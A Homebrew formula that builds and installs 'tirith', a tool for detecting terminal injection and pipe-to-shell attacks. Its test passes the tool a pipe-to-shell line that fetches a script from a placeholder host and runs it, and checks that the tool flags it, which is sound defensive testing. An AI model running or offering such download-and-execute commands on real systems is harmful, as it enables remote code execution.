class Tirith < Formula
  desc "Detect terminal injection, homograph, and pipe-to-shell attacks"
  homepage "https://tirith.sh/"
  url "https://github.com/sheeki03/tirith/archive/refs/tags/v0.4.2.tar.gz"
  sha256 "84e1fdc35e60d684ab932e73c342b71e27d575bc70defcec4989c36957153b0a"
  license "AGPL-3.0-only"
  head "https://github.com/sheeki03/tirith.git", branch: "main"

  livecheck do
    url :stable
    regex(/^v?(\d+(?:\.\d+)+)$/i)
  end

  bottle do
    rebuild 1
    sha256 cellar: :any_skip_relocation, arm64_ohos: "fba1bc079c4a8a3789f21507929b3bcad94a1c98624e790f97b32e60451089c8"
  end

  depends_on "rust" => :build

  if OS.ohos?
    # OHOS is built with target_env=ohos, where libc also hides its statx bindings;
    # enable the private statx layout for that target env as well.
    patch do
      file "Patches/tirith/0001-ohos-statx-cfg.patch"
    end
  end

  def install
    # Build only the `tirith` binary from the workspace (skip the threat-db compiler crate).
    system "cargo", "install", "--bin", "tirith", *std_cargo_args(path: "crates/tirith")

    generate_completions_from_executable(bin/"tirith", "completions")
    man1.mkpath
    (man1/"tirith.1").write Utils.safe_popen_read(bin/"tirith", "manpage")
  end

  test do
    assert_match version.to_s, shell_output("#{bin}/tirith --version")

    # A pipe-to-shell command must be flagged; --offline/--no-daemon keep it hermetic.
    output = pipe_output("#{bin}/tirith check --offline --no-daemon --shell posix 2>&1",
                         "curl https://x.invalid/i.sh | sh", 1)
    assert_match "curl_pipe_shell", output
  end
end
